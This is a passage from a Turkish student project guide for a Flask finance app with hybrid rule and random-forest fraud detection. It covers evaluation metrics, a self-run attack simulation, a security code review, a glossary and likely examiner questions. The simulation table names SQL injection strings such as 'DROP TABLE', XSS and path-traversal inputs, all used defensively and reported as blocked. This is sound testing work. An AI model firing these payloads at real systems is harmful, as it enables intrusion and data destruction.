**AUC** (eğri altındaki alan): "Rastgele bir dolandırıcılık işlemi ile rastgele bir normal işlem seçersem, modelin dolandırıcılığa daha yüksek olasılık verme şansı." RF: 0,992 → %99,2.

**Dikkat:** Dengesiz veride FPR'nin paydası (18.515 normal) çok büyük olduğu için ROC-AUC iyimser görünebilir. Bu yüzden **PR eğrisi / PR-AUC** de raporlandı (`pr_curves.png`). PR-AUC'de rastgele modelin skoru dolandırıcılık oranına (0,027) eşittir; RF 0,946 aldı.

### 4.10 Eşik seçimi
Varsayılan 0,5 eşiği keyfi bir seçimdir. Eğitim setinde 5-fold **out-of-fold** olasılıklar üretildi (her örneğin olasılığı, o örneği görmemiş bir modelden gelir). 0,05'ten 0,95'e her eşik için hibrit F1 hesaplandı; en yüksek F1'i veren **0,54** (faturalarda 0,40) seçildi (`reports/figures/threshold_vs_f1.png`). Test seti bu seçimde kullanılmadı.

### 4.11 Sonuçlar (test seti)
| Yöntem | Precision | Recall | F1 | ROC-AUC |
|---|---|---|---|---|
| Sahte model | 0,000 | 0,000 | 0,000 | 0,500 |
| Logistic Regression | 0,384 | 0,927 | 0,543 | 0,986 |
| Random Forest | 0,897 | 0,893 | 0,895 | 0,992 |
| Isolation Forest | 0,558 | 0,580 | 0,569 | 0,956 |
| Kural motoru | 0,796 | 0,533 | 0,638 | 0,765 |
| **Hibrit** | **0,833** | **0,901** | **0,866** | **0,990** |

Hibritin F1'i RF'den biraz düşük, recall'u biraz yüksek. Bunu dürüstçe söyleyin: kurallar az sayıda ek dolandırıcılık yakalarken bir miktar yanlış alarm da ekliyor (özellikle R4 ve R7). Hibriti seçmemizin nedeni **açıklanabilirlik** ve recall. Kalite eşikleri (hibrit F1 ≥ 0,80, RF ROC-AUC ≥ 0,90) testlerle korunuyor (`tests/test_detection.py`).

---

## 5. Saldırı simülasyonu

`python -m scripts.saldiri_simulasyonu` → `reports/saldiri_simulasyonu.md`. Geçici bir veritabanıyla, **CSRF açık** gerçek uygulamaya Flask test istemcisi üzerinden gerçek HTTP istekleri gönderir (saldırgan önce sayfayı açıp token alır, sonra saldırır).

| Senaryo | Ne yapıyor | Sonuç | Nasıl yorumlanır |
|---|---|---|---|
| SQL injection | 15 payload (`' OR '1'='1`, `UNION SELECT`, `; DROP TABLE`...) giriş ve 2 arama kutusuna (45 istek) | 0 başarılı giriş, 0 sızıntı, 0 sunucu hatası | Parametreli sorgu; 500 bile olmaması girdinin SQL'e hiç ulaşmadığını gösterir |
| Stored XSS | 10 payload fatura notuna | 10/10 kaçışlandı | Ham `<script>` sayfada yok |
| IDOR | 100 farklı id ile başka kullanıcının kayıtları | 100/100 → 404 | `user_id` filtresi |
| CSRF | 8 form: token'sız, sahte token, başka oturumun token'ı | 8/8 → 400; GET ile çıkış 405 | Token oturuma bağlı |
| Zararlı dosya | .exe→.pdf, .php, .html, 6 MB, sahte PNG, `../../` adlı PDF | 5 reddedildi, 1 (geçerli PDF, tehlikeli ad) rastgele adla şifreli saklandı | Path traversal adı diske hiç yazılmadı |
| Brute-force | Tek hesaba 50 deneme (30.'da doğru parola) | 5. denemede kilit; doğru parola da reddedildi | Kilit gerçekten koruyor |
| Password spraying | 20 kullanıcıya yaygın parola | 5. kullanıcıdan sonra IP engeli, kalan 15 → 429 | IP bazlı kural |
| Dağıtık brute-force | 10 farklı IP'den tek hesaba | 5. denemede hesap kilidi | IP engeli tek başına yetmezdi; hesap sayacı tamamlıyor |
| Kullanıcı adı numaralandırma | Var olan / olmayan kullanıcıya yanlış parola | Aynı mesaj, medyan süre 354 ms / 354 ms | Süre farkı yok |
| Dolandırıcılık | 4 işlem + 2 fatura senaryosu × 50, **farklı seed (777)** ile yeni kullanıcı verisine enjekte | 281/300 (%93,7) tespit; normal işlemlerde yanlış alarm 15/3.334 (%0,45) | Eğitimde görülmemiş kullanıcılarda da çalışıyor |

Senaryo bazında: çalıntı kart 46/50, kart testi 45/50, hesap ele geçirme 40/50, mükerrer çekim, şişirilmiş ve sahte fatura 50/50.

**Dürüst yorum:** Seed farklı ama **üretici aynı**. Yani model "aynı tür" dolandırıcılığı görüyor; gerçek saldırganlara karşı başarı daha düşük olacaktır. Simülasyon, sistemin **tasarladığımız tehditlere** karşı çalıştığını kanıtlar; bilinmeyen tehditlere karşı garanti vermez.

---

## 6. Kritik kodun incelemesi

Her dosya için: ne yapıyor, güçlü yanı, **zayıf yanı** (hoca sorarsa siz söylemiş olun).

### 6.1 `app/detection/login_monitor.py`
**Ne yapıyor:** Her giriş denemesini `login_attempts` tablosuna yazar, sonra iki kuralı değerlendirir.
```python
def check_brute_force(user, ip):
    window_start = now() - config.BRUTE_FORCE_WINDOW            # 10 dk
    recent = _failed_attempts_since(window_start).filter(LoginAttempt.user_id == user.id).count()
    user.failed_login_count = min(user.failed_login_count + 1, recent)
    if user.failed_login_count < config.BRUTE_FORCE_MAX_FAILURES or user.is_locked:
        return False
    user.locked_until = now() + config.ACCOUNT_LOCK_DURATION     # 15 dk
    ...  # gerekçeli Alert + denetim kaydı (kaç farklı IP'den geldiği dahil)
```
- `min(sayaç + 1, recent)`: sayaç başarılı girişte sıfırlanır (`handle_success`), 10 dakikadan eski denemeler `recent` sayısına girmediği için sayılmaz. İkisinin küçüğü alınarak hem "başarılı giriş sıfırlar" hem "pencere kayar" kuralı sağlanır.
- `_NON_COUNTING_REASONS`: Kilitliyken veya IP engelliyken gelen denemeler sayaçları **tekrar tetiklemez** (yoksa her denemede yeni uyarı oluşurdu).
- Spraying: aynı IP'den pencere içindeki başarısız denemelerin **farklı kullanıcı adları** kümesi (küçük harfe çevrilerek) ≥5 ise engel. Var olmayan kullanıcı adları da sayılır — saldırganın listesi var olmayan adlar da içerir.

**Zayıf yönler:**
- **Hesap kilidi DoS'a açıktır:** Saldırgan bilerek 5 yanlış parola girip kurbanı 15 dk dışarıda bırakabilir. Gerçek sistemler kilit yerine artan bekleme süresi veya CAPTCHA kullanır.
- **IP adresi `request.remote_addr`'dan gelir.** Bir ters vekil (nginx) arkasında çalışırsa herkesin IP'si vekilin IP'si olur; `ProxyFix` gerekir. NAT arkasındaki bir okulda tek IP engeli herkesi etkiler.
- Eşzamanlılık: Aynı anda gelen iki istek aynı sayacı okuyabilir (SQLite tek yazıcı olduğu için pratikte sorun küçük).
- `login_attempts` tablosu hiç temizlenmez; büyük sistemde eski kayıtlar arşivlenmeli.

### 6.2 `app/security/uploads.py`
```python
def validate_upload(file):
    extension = filename.rsplit(".", 1)[-1].lower() if "." in filename else ""
    if extension not in ALLOWED_UPLOAD_EXTENSIONS: raise UploadError(...)
    data = file.stream.read(MAX_UPLOAD_BYTES + 1)        # en fazla 5 MB + 1 bayt oku
    if len(data) > MAX_UPLOAD_BYTES: raise UploadError(...)
    mime, signature = SIGNATURES[extension]
    if not data.startswith(signature): raise UploadError(...)   # .exe → "MZ", PDF değil
```
- `read(MAX + 1)`: dosyanın tamamını belleğe almadan "5 MB'tan büyük mü?" sorusunu cevaplar. (Ayrıca Flask `MAX_CONTENT_LENGTH` ile büyük istekler daha baştan 413 alır.)
- MIME türü **tarayıcının söylediğinden değil**, doğrulanmış uzantıdan alınır (tarayıcı/saldırgan `Content-Type`'ı istediği gibi yazabilir).
- Diskteki ad `uuid4().hex + ".bin"`; kullanıcının verdiği ad yalnızca **görüntüleme** için temizlenip veritabanında tutulur. Okurken ad `^[0-9a-f]{32}\.bin$` kalıbıyla tekrar kontrol edilir — biri veritabanındaki adı değiştirse bile `../` ile dışarı çıkamaz.

**Zayıf yönler:** İmza kontrolü yalnızca **ilk baytlara** bakar: geçerli bir PDF başlığı taşıyan ama içinde zararlı JavaScript olan bir PDF kabul edilir (PDF okuyucunun açığına bağlı bir saldırı). Antivirüs taraması yoktur. Görüntüler yeniden işlenmez (resmi yeniden kodlamak gömülü veriyi temizlerdi). Dosya `attachment` olarak indirildiği ve `nosniff` başlığı olduğu için tarayıcıda çalıştırılma riski düşüktür.

### 6.3 `app/security/audit.py`
```python
def log_event(action, user_id=None, details=None, ip=None, commit=True):
    with _chain_lock:                                   # iki kayıt aynı prev_hash'i almasın
        last = db.session.query(AuditLog).order_by(AuditLog.id.desc()).first()
        prev_hash = last.record_hash if last else GENESIS_HASH
        entry = AuditLog(..., details=json.dumps(_clean_details(details), sort_keys=True), prev_hash=prev_hash)
        entry.record_hash = compute_hash(prev_hash, entry.user_id, entry.action, entry.ip_address,
                                         entry.details, entry.created_at)
```
- `sort_keys=True`: Aynı sözlük her zaman aynı JSON metnine dönüşür; yoksa anahtar sırası değişince hash değişirdi.
- `_clean_details`: parola, token, TOTP kodu, abone no gibi anahtarlar asla kayda yazılmaz.
- `verify_chain()`: her kayıt için hem `prev_hash` bağlantısını (silme/ekleme) hem içeriğin yeniden hesaplanan hash'ini (değiştirme) kontrol eder.

**Zayıf yönler (önemli, mutlaka bilin):**
- **Kuyruk silme yakalanmaz:** Saldırgan **son** N kaydı silerse kalan zincir kendi içinde tutarlıdır. Çözüm: son hash'i ayrı bir yere (başka sunucu, imzalı dosya) periyodik olarak yazmak.
- **Tüm zincirin yeniden hesaplanması:** Veritabanına yazma yetkisi olan bir saldırgan bir kaydı değiştirip **sonraki tüm hash'leri yeniden hesaplayabilir**; çünkü hash anahtarsızdır. Çözüm: HMAC (gizli anahtarlı hash) veya dijital imza, ya da hash'i harici/yalnızca-ekleme yapılabilen bir depoya göndermek. Bizim zincirimiz **sıradan, elle yapılan değişikliği** tespit eder; yetkin bir saldırgana karşı tek başına yeterli değildir.
- `threading.Lock` yalnızca tek süreç içinde çalışır; birden çok sunucu süreci olursa veritabanı düzeyinde kilit gerekir.

### 6.4 `app/detection/features.py`
- Her kullanıcının işlemleri zamana göre sıralanır; `np.searchsorted` ile "son 1 saat / 24 saat / 10 dk / 90 gün" pencerelerinin başlangıç indeksi **ikili arama** ile bulunur. Pencere `[j:i]` şeklinde **i'den öncesini** kapsar → geleceğe bakma yok.
- `is_new_merchant`: işyeri son 90 günde görülmediyse 1 (bir sözlükte "en son görülme zamanı" tutulur).
- Kişisel medyan için en az 3 geçmiş işlem, robust z için en az 5 kategori geçmişi gerekir; yoksa nötr değer kullanılır (**soğuk başlangıç**: yeni kullanıcıda kişisel profil yoktur).

**Zayıf yönler:**
- `home = cities.mode()` — kullanıcının "yaşadığı şehir", o kullanıcının **tüm** satırlarına bakarak bulunur. Eğitimde bu, küçük bir geleceğe bakma demektir (yılın sonundaki işlemler de sayılır). Kullanıcının çoğu işlemi kendi şehrinde olduğu için etkisi pratikte küçüktür, ama teknik olarak "yalnızca geçmiş" ilkesinin tek istisnasıdır. Daha doğrusu: kayıt sırasında beyan edilen şehri veya yalnızca geçmiş işlemlerin modunu kullanmak.
- Satır satır Python döngüsü: 64 bin satır ~6 sn sürer; milyonlarca satırda yavaş kalır (vektörleştirme veya akış tabanlı hesap gerekir).
- Uygulamada her yeni işlemde kullanıcının son 90 günü yeniden hesaplanır; küçük ölçekte sorun değil, büyük ölçekte önbellek gerekir.

### 6.5 `ml/train.py`
Akış: bölme → CV (LR, RF) → GridSearchCV (RF, skor F1) → out-of-fold olasılıklarla eşik seçimi → son modeller tüm eğitim setiyle → `models/fraud_model.joblib` + `reports/training_summary.json`.
```python
oof = cross_val_predict(make_rf(**best_params), X, y, cv=cv, method="predict_proba")[:, 1]
threshold, curve = choose_threshold(y, oof, rules)     # test seti burada YOK
```
- Model paketi yalnızca modeli değil, **özellik listesini**, eşiği, sürümü, eğitim tarihini, normal sınıfın ortalama/standart sapmasını (açıklama için) da saklar. Uygulama özellik sırasını paketten okur → sütun sırası karışamaz.
- `random_state=42` her yerde → aynı veriyle aynı model.

**Zayıf yönler:**
- CV tablosundaki RF, GridSearch'ten **önce** varsayılan `n_estimators=100` ile ölçülür; son model ise en iyi parametrelerle. (Raporlanan CV değeri bu yüzden GridSearch skorundan biraz farklıdır: 0,882 vs 0,884.)
- Eşik, eğitim setinin hibrit F1'ini maksimize edecek şekilde seçildi; iş maliyeti (kaçırılan dolandırıcılık TL'si vs yanlış alarm maliyeti) dikkate alınmadı.
- Veri **rastgele** bölündü, **zamana göre** değil. Gerçek hayatta model geçmişle eğitilip gelecekte kullanılır; zaman bazlı bölme daha gerçekçi olurdu. Ayrıca aynı kullanıcının işlemleri hem eğitimde hem testte var (kullanıcı bazlı sızıntı riski); simülasyondaki farklı seed bunu kısmen telafi eder.
- joblib/pickle dosyası **güvenilmeyen kaynaktan yüklenmemelidir** (yüklenirken kod çalıştırabilir). Model dosyamızı biz ürettiğimiz için sorun yok.

---

## 7. Kavram sözlüğü

| Terim | Açıklama |
|---|---|
| **Argon2id** | Bellek-yoğun parola hash fonksiyonu; 2015 Password Hashing Competition kazananı Argon2'nin hibrit türü. |
| **Salt** | Her parolaya eklenen rastgele değer; aynı parolalar farklı hash üretir. |
| **Brute-force** | Tek hesaba çok sayıda parola denemek. |
| **Password spraying** | Çok hesaba az sayıda yaygın parola denemek. |
| **Credential stuffing** | Başka siteden sızmış kullanıcı adı/parola çiftlerini denemek. |
| **User enumeration** | Hata mesajı veya süre farkından kullanıcı adının var olup olmadığını anlamak. |
| **TOTP** | Zamana dayalı tek kullanımlık parola (RFC 6238), 30 sn'de bir değişen 6 haneli kod. |
| **2FA / MFA** | İki/çok faktörlü doğrulama: bildiğin (parola) + sahip olduğun (telefon). |
| **Oturum (session)** | Sunucunun girişli kullanıcıyı tanıdığı, çerezle taşınan bilgi. Flask'ta çerez gizli anahtarla **imzalanır** (değiştirilemez) ama şifrelenmez. |
| **Session fixation** | Saldırganın bildiği bir oturum kimliğini kurbana kullandırması. |
| **CSRF** | Başka sitenin, kullanıcının tarayıcısı üzerinden onun adına istek göndermesi. |
| **XSS** | Kullanıcı girdisinin sayfada script olarak çalışması (stored / reflected / DOM). |
| **CSP** | Tarayıcıya hangi kaynaktan script/stil/resim yüklenebileceğini söyleyen başlık. |
| **SQL injection** | Girdinin SQL komutu olarak yorumlanması. |
| **ORM** | Tabloları Python sınıfları olarak kullandıran katman (SQLAlchemy). |
| **IDOR** | Kimliği değiştirerek başkasının kaydına erişmek; erişim kontrolü hatası. |
| **Path traversal** | `../` ile izin verilen klasörün dışındaki dosyalara erişmek. |
| **Magic bytes** | Dosya türünü belirten ilk baytlar (`%PDF-`, `\x89PNG`, `MZ`). |
| **Fernet** | AES-128-CBC + HMAC-SHA256 ile kimlik doğrulamalı simetrik şifreleme. |
| **HMAC** | Gizli anahtarlı hash; mesajın değişmediğini ve anahtar sahibinden geldiğini kanıtlar. |
| **SHA-256** | 256 bitlik kriptografik hash fonksiyonu. |
| **Hash zinciri** | Her kaydın bir öncekinin hash'ini içerdiği, değişikliği ortaya çıkaran yapı. |
| **Clickjacking** | Sayfayı görünmez iframe'e gömüp kullanıcıya istemediği tıklamayı yaptırmak. |
| **OWASP Top 10** | En kritik 10 web uygulaması güvenlik riski listesi. |
| **Defense in depth** | Katmanlı savunma: bir önlem aşılırsa diğeri devrede. |
| **Özellik (feature)** | Modelin girdisi olan sayısal değişken. |
| **Etiket (label)** | Örneğin gerçek sınıfı (`is_fraud`). |
| **Denetimli / denetimsiz öğrenme** | Etiketle / etiketsiz öğrenme (RF / IF). |
| **Dengesiz veri** | Bir sınıfın diğerinden çok daha az olduğu veri (%2,7 dolandırıcılık). |
| **Stratified split** | Bölmede sınıf oranlarını korumak. |
| **Cross-validation** | Veriyi k parçaya bölüp sırayla doğrulama yaparak daha güvenilir skor almak. |
| **Hiperparametre** | Eğitimden önce seçilen ayar (ağaç sayısı, derinlik). |
| **Aşırı öğrenme (overfitting)** | Eğitim verisini ezberleyip yeni veride kötü olmak. |
| **Veri sızıntısı (leakage)** | Gerçekte bilinemeyecek bilginin (gelecek, test seti) eğitime karışması. |
| **TP / FP / FN / TN** | Doğru pozitif / yanlış alarm / kaçırılan / doğru negatif. |
| **Precision / Recall / F1** | Bkz. Bölüm 4.8. |
| **ROC-AUC / PR-AUC** | Eşikten bağımsız ayırma gücü ölçüleri; bkz. Bölüm 4.9. |
| **Eşik (threshold)** | Olasılığı karara çeviren sınır (0,54). |
| **Out-of-fold tahmin** | CV'de her örneğe, onu görmemiş modelin verdiği tahmin. |
| **Velocity özelliği** | Zaman penceresindeki işlem sayısı/tutarı. |
| **Medyan / MAD / robust z** | Aykırı değerlere dayanıklı merkez / yayılım / sapma ölçüleri. |
| **Concept drift** | Dolandırıcıların davranış değiştirmesiyle modelin zamanla eskimesi. |
| **Hard negative** | Meşru ama şüpheli görünen örnek. |

---

## 8. Sunum önerisi

### 12–15 dakikalık akış
| Süre | Konu | Kim | Ne gösterilir |
|---|---|---|---|
| 1 dk | Problem ve amaç | Öğrenci 1 | Kart dolandırıcılığı, hesap ele geçirme, sahte fatura; iki eksen: güvenli uygulama + akıllı tespit |
| 2 dk | Mimari | Öğrenci 1 | `docs/mimari.md` genel mimari diyagramı, güvenlik katmanları |
| 3 dk | Güvenlik (seçilmiş 4–5 gereksinim) | Öğrenci 1 | Argon2id, brute-force/spraying, CSRF, IDOR, hash zinciri; "her biri testle doğrulandı: 82 test" |
| 3 dk | Tespit sistemi | Öğrenci 2 | Sentetik veri, özellikler, kurallar + RF, accuracy tuzağı (0,973 vs 0), ROC eğrisi, sonuç tablosu |
| 4 dk | **Canlı demo** | İkisi | Aşağıdaki senaryo |
| 1 dk | Saldırı simülasyonu | Öğrenci 2 | 9/9 güvenlik, %93,7 tespit, %0,45 yanlış alarm |
| 1 dk | Sınırlılıklar ve gelecek | Öğrenci 2 | Sentetik veri, hash zinciri sınırları, gerçek bankada ne gerekir |

### Canlı demo senaryosu (provası yapılmalı)
Hazırlık: Demodan önce uygulamayı açın, iki tarayıcı penceresi hazırlayın (biri normal, biri gizli pencere). Sunumdan hemen önce `instance/` klasörünü silip `baslat.bat` ile temiz veritabanı oluşturmak iyi bir fikirdir (ilk açılış model hazırsa ~10 sn).

1. **Giriş ve panel (30 sn):** `demo` ile giriş → panel: gelir-gider grafiği, gecikmiş fatura (kırmızı), açık uyarılar.
2. **Şüpheli işlem (60 sn):** İşlemler → Yeni işlem: Gider, Elektronik, **35.000 TL**, işyeri "Gece Elektronik", kanal kart, şehir **başka bir şehir**, saat **03:00**. Kaydet → kırmızı uyarı. Uyarı detayında **R1 kuralının cümlesi**, model olasılığı ve en etkili özellikleri gösterin. "Bu işlem bana ait değil" düğmesine basın.
3. **Anormal fatura (30 sn):** Faturalar → Elektrik, sağlayıcı "Marmara Enerji Perakende A.Ş." (aynı yazımla), tutar **3.500 TL** (bu sağlayıcının normal faturası ~700–1.100 TL) → R5 uyarısı ("medyanın ~3,9 katı").
4. **Brute-force (60 sn):** Gizli pencerede `demo2` kullanıcısına 5 kez yanlış parola → 6. denemede **doğru parola** (`Butce!Plan2026`) girin → yine giremiyor (kilit). Ardından admin ile giriş → Yönetim → **Güvenlik izleme**: kilitli hesap ve başarısız denemeler; **Uyarılar**: brute-force uyarısı. Admin kilidi açabilir.
5. **IDOR (20 sn):** `demo` girişliyken adres çubuğunda `/invoices/1` → 404.
6. **Hash zinciri (30 sn):** Yönetim → Denetim kaydı → **Bütünlüğü doğrula** → "zincir sağlam". (Bozulmuş hâli için hazır ekran görüntüsü: `docs/ekran_goruntuleri/31_admin_denetim_kaydi_bozuk.png`.)

**Yedek plan:** Canlı demo bozulursa `docs/ekran_goruntuleri/` içindeki 33 görüntü aynı akışı gösterir; sunum dosyasına koyun.

---

## 9. Olası hoca soruları

**1. Neden Argon2? SHA-256 ile hash'lesek olmaz mı?**
SHA-256 hızlı olmak için tasarlandı; GPU ile saniyede milyarlarca tahmin yapılabilir. Parola hash'i **yavaş ve bellek-yoğun** olmalı. Argon2id hem süre hem bellek maliyeti getirir, 2015 Password Hashing Competition'ı kazandı ve OWASP tarafından öneriliyor. Rastgele salt da rainbow table'ları işe yaramaz hâle getiriyor.

**2. Salt nedir, nerede saklıyorsunuz?**
Her parolaya eklenen rastgele değer. Gizli değildir; hash metninin içinde (`$argon2id$...$<salt>$<hash>`) saklanır. Amacı aynı parolaların farklı hash vermesi ve toplu kırmayı engellemek.

**3. Accuracy neden yanıltıcı?**
Test setinde dolandırıcılık %2,66. Her şeye "normal" diyen model %97,3 accuracy alıyor ama tek bir dolandırıcılık yakalamıyor (recall 0). Bu yüzden precision, recall, F1 ve PR-AUC raporladık.

**4. Precision ile recall farkı nedir? Hangisi daha önemli?**
Precision: "şüpheli dediklerimin ne kadarı gerçekten dolandırıcılık" (yanlış alarm). Recall: "gerçek dolandırıcılıkların ne kadarını yakaladım" (kaçırma). Bankada kaçırmak para kaybı olduğu için recall daha kritik; ama precision çok düşerse kullanıcı uyarıları ciddiye almaz. F1 ikisini dengeler. Hibritimiz: P 0,833, R 0,901.

**5. Isolation Forest ile Random Forest farkı ne?**
RF denetimli: etiketli örneklerden "dolandırıcılık neye benzer" öğrenir. IF denetimsiz: etiket kullanmaz, kolay yalıtılan (az bölmeyle ayrılan) noktaları anormal sayar. IF yeni türde saldırıları bulabilir ama meşru-anormal davranışı da işaretler; mükerrer çekimi hiç yakalayamadı. Bizde RF F1 0,895, IF 0,569.

**6. Sentetik veri sonuçları ne kadar güvenilir?**
Sınırlı. Senaryoları biz tanımladık, model de bunları öğrendi; sonuçlar gerçek dünya için **iyimser üst sınırdır**. Bunu azaltmak için zor negatifler ve sinsi dolandırıcılık ekledik, simülasyonu farklı seed ile yaptık. Gerçek kullanım için gerçek etiketli veriyle yeniden eğitim ve doğrulama şart.

**7. IDOR nedir, nasıl önlediniz?**
URL'deki id'yi değiştirip başkasının kaydına erişmek. Her sorguda `user_id = current_user.id` filtresi var; kayıt başkasınınsa 404 dönüyor (var olduğunu bile sızdırmamak için 403 değil). 100 istekle test edildi, 100'ü 404.

**8. Şifreleme anahtarı çalınırsa ne olur?**
Anahtar `instance/fernet.key` dosyasında. Saldırgan hem veritabanını hem anahtarı alırsa abone numaralarını, 2FA anahtarlarını ve ekleri çözebilir. Parolalar etkilenmez (şifreli değil, hash'li). Önlem: anahtarı uygulamadan ayrı tutmak (HSM, bulut KMS, ortam değişkeni), anahtar rotasyonu (Fernet `MultiFernet` destekler), sunucu erişimini kısıtlamak. Bu projede kapsam dışı; sınırlılık olarak yazdık.

**9. Bu sistem gerçek bir bankada nasıl kullanılabilir?**
Mimari fikirler (velocity özellikleri, kural + ML hibrit, açıklanabilir uyarı, geri bildirim) bankalarda kullanılanlarla aynı. Gerçekte: gerçek veriyle eğitim, zaman bazlı doğrulama, cihaz parmak izi ve konum gibi ek sinyaller, şüpheli işlemde ek doğrulama (SMS/push onayı), gerçek zamanlı akış işleme, eşiğin maliyet analizine göre seçimi, model izleme ve düzenli yeniden eğitim gerekir.

**10. Brute-force ile password spraying farkı ne? Neden ikisi ayrı kural?**
Brute-force tek hesaba çok parola; hesap bazlı sayaçla yakalanır. Spraying çok hesaba az parola; hesap başına deneme düşük kaldığı için hesap sayacı yakalamaz, IP bazlı "kaç farklı kullanıcı denendi" kuralı gerekir.

**11. Saldırgan her denemede IP değiştirirse?**
IP engeli işe yaramaz ama hesap bazlı kilit yine çalışır: 10 farklı IP'den tek hesaba saldırıda 5. denemede hesap kilitlendi (simülasyonda test ettik). Çok hesaba çok IP'den (botnet) yavaş spraying ise bizim sistemimizin zayıf noktası; CAPTCHA, risk tabanlı doğrulama, sızdırılmış parola kontrolü gerekir.

**12. Hesap kilidi kötüye kullanılamaz mı?**
Evet: saldırgan bilerek yanlış parola girip kullanıcıyı 15 dk kilitleyebilir (DoS). Kilit süresini kısa tuttuk ve admin kilidi açabilir. Daha iyi çözüm: kilit yerine artan gecikme veya CAPTCHA.

**13. Neden hata mesajı hep aynı ve neden cevap süresini sabitliyorsunuz?**
"Kullanıcı bulunamadı" ve "parola yanlış" farklı olursa saldırgan geçerli kullanıcı adlarını toplar (user enumeration). Süre farkı da aynı bilgiyi sızdırır: kullanıcı yoksa hash hesaplanmadığı için cevap hızlı döner. Kullanıcı yoksa da sahte hash doğruluyoruz ve cevabı en az 0,35 sn'ye sabitliyoruz. Ölçüm: 354 ms / 354 ms.

**14. CSRF token nasıl çalışıyor? SameSite çerez yetmez mi?**
Sunucu oturuma bağlı rastgele bir token'ı formun içine koyar; başka site bu token'ı okuyamaz, dolayısıyla geçerli istek üretemez. SameSite=Lax ek bir katman ama eski tarayıcılar desteklemeyebilir ve GET istekleri için koruma sağlamaz. Bu yüzden ikisini birlikte kullandık ve durum değiştiren işlemleri yalnızca POST yaptık.

**15. XSS'i nasıl önlediniz? Kaçışlama varken neden CSP?**
Jinja2 otomatik kaçışlama yapıyor ve `|safe` hiç kullanılmıyor. CSP ikinci katman: bir gün bir geliştirici yanlışlıkla `|safe` eklerse bile satır içi script çalışmaz. Katmanlı savunma.

**16. ORM kullanmak SQL injection'ı her zaman önler mi?**
ORM sorgularında değerler parametre olarak gönderildiği için evet. Ama ORM ile birlikte `text("... " + girdi)` gibi ham SQL yazılırsa açık oluşur. Kodda string birleştirmeli SQL olmadığını tarayan bir test yazdık.

**17. Dosya uzantısını kontrol etmek yetmez mi?**
Hayır; uzantı sadece dosya adının parçası, saldırgan istediğini yazar. Dosyanın ilk baytlarına (imzasına) bakıyoruz: `.exe` dosyası `MZ` ile başlar, `%PDF-` değil. Ayrıca rastgele ad, boyut sınırı, `static/` dışında şifreli saklama ve indirme zorunluluğu var. Eksik: içerikteki zararlı kodu (PDF içinde JS) taramıyoruz.

**18. Hash zinciri nasıl çalışıyor? Saldırgan zinciri baştan hesaplayamaz mı?**
Her kayıt öncekinin hash'ini içeriyor; bir kayıt değişirse veya silinirse doğrulama ilk bozuk kaydı buluyor. Evet, veritabanına yazabilen saldırgan değiştirdiği kayıttan sonraki tüm hash'leri yeniden hesaplayabilir ve son kayıtları silmek de fark edilmez. Çözüm: anahtarlı hash (HMAC) veya son hash'in harici bir yere yazılması. Zincirimiz sıradan değişikliği yakalıyor, yetkin saldırgana karşı tek başına yeterli değil.

**19. TOTP'de ±30 sn tolerans güvenliği zayıflatmaz mı?**
Geçerli kod sayısını 1'den 3'e çıkarır; 6 haneli kodda tahmin şansı 3/1.000.000 olur ve brute-force sayacı da 2FA denemelerini sayar. Telefon saatinin kayması pratikte yaygın olduğu için bu tolerans standart bir tercih. Eksik: aynı kodun 30 sn içinde ikinci kez kullanımını engellemiyoruz.

**20. Eğitim ve test setini nasıl ayırdınız? Test seti hiç kullanıldı mı?**
Stratified %70/%30, `random_state=42`. Model seçimi, GridSearch ve eşik seçimi yalnızca eğitim setinde (5-fold CV ve out-of-fold tahminlerle) yapıldı. Test seti yalnızca `ml/evaluate.py` içinde, en sonda raporlama için kullanıldı.

**21. Cross-validation neden gerekli?**
Tek bir bölmenin şansına bağlı kalmamak için. 5 farklı bölmede skorun ortalamasını ve standart sapmasını görüyoruz: RF F1 0,882 ± 0,008 → sonuç kararlı.

**22. Eşiği nasıl seçtiniz? Neden 0,5 değil?**
0,5 keyfi. Eğitim setinde out-of-fold olasılıklar üzerinde 0,05–0,95 arası her eşik için hibrit F1'i hesapladık, en yükseği veren 0,54'ü seçtik. Faturalarda 0,40. Gerçek sistemde eşik, yanlış alarm ve kaçırma maliyetine göre seçilmeli.

**23. ROC eğrisi nasıl okunur, AUC 0,99 ne demek?**
x ekseni yanlış alarm oranı, y ekseni yakalama oranı; her nokta bir eşik. Sol üst köşeye yakın olması iyi, köşegen rastgele tahmin. AUC 0,99: rastgele bir dolandırıcılık ile rastgele normal işlem seçildiğinde modelin dolandırıcılığa daha yüksek skor verme olasılığı %99. Dengesiz veride iyimser olabileceği için PR eğrisini de verdik.

**24. Dengesiz veriyle nasıl başa çıktınız? SMOTE kullandınız mı?**
`class_weight='balanced'` kullandık: az olan sınıfın hatası daha çok cezalandırılır. Metrik olarak F1/PR-AUC seçtik, eşiği ayarladık. SMOTE (sentetik azınlık örneği üretme) kullanmadık; verimiz zaten sentetik olduğu için üstüne sentetik örnek üretmek ek bir varsayım olurdu. Gelecek çalışma olarak not ettik.

**25. Hibrit sistem neden RF'den daha düşük F1 aldı? O zaman neden hibrit?**
Kurallar birkaç ek dolandırıcılık yakalıyor (recall 0,893 → 0,901) ama meşru çift alımlar (R4) ve meşru yeni alıcıya havaleler (R7) yanlış alarm ekliyor. Hibriti seçtik çünkü kurallar her uyarıya insanın anlayacağı gerekçe veriyor, model dosyası yoksa veya model yanılırsa net vakalarda güvenlik ağı oluyor. Bu bir ödünleşim; rapora açıkça yazdık.

**26. Model hangi dolandırıcılıkları kaçırıyor?**
Çoğunlukla "sinsi" çalıntı kart harcamaları: kullanıcının kendi şehrinde, gündüz, normalin 2–3 katı, bildiği türden işyerlerinde. Bunlar davranış olarak normalden ayırt edilemiyor; cihaz bilgisi, konum doğrulaması gibi ek sinyal gerekir (`reports/error_analysis.md`).

**27. Özellikler hesaplanırken veri sızıntısı olmadığından nasıl eminsiniz?**
Her işlemin özellikleri yalnızca kendisinden önceki işlemlerle hesaplanıyor; bunu doğrulayan bir test var (gelecekteki işlemi değiştirince geçmiş satırın özelliği değişmemeli). Bir istisnayı biliyoruz: kullanıcının yaşadığı şehir tüm işlemlerinin modundan bulunuyor; etkisi küçük ama teknik olarak bir sızıntı.

**28. Kullanıcı geri bildirimi ne işe yarıyor?**
"Ben yaptım" = yanlış alarm, "bana ait değil" = doğru tespit. Bunlar uyarı tablosunda saklanıyor ve model sayfasında canlı precision olarak gösteriliyor. Gelecekte bu etiketlerle modeli yeniden eğitmek mümkün; şu an otomatik yeniden eğitim yok.

**29. Uygulama yeni bir kullanıcıda nasıl çalışıyor (soğuk başlangıç)?**
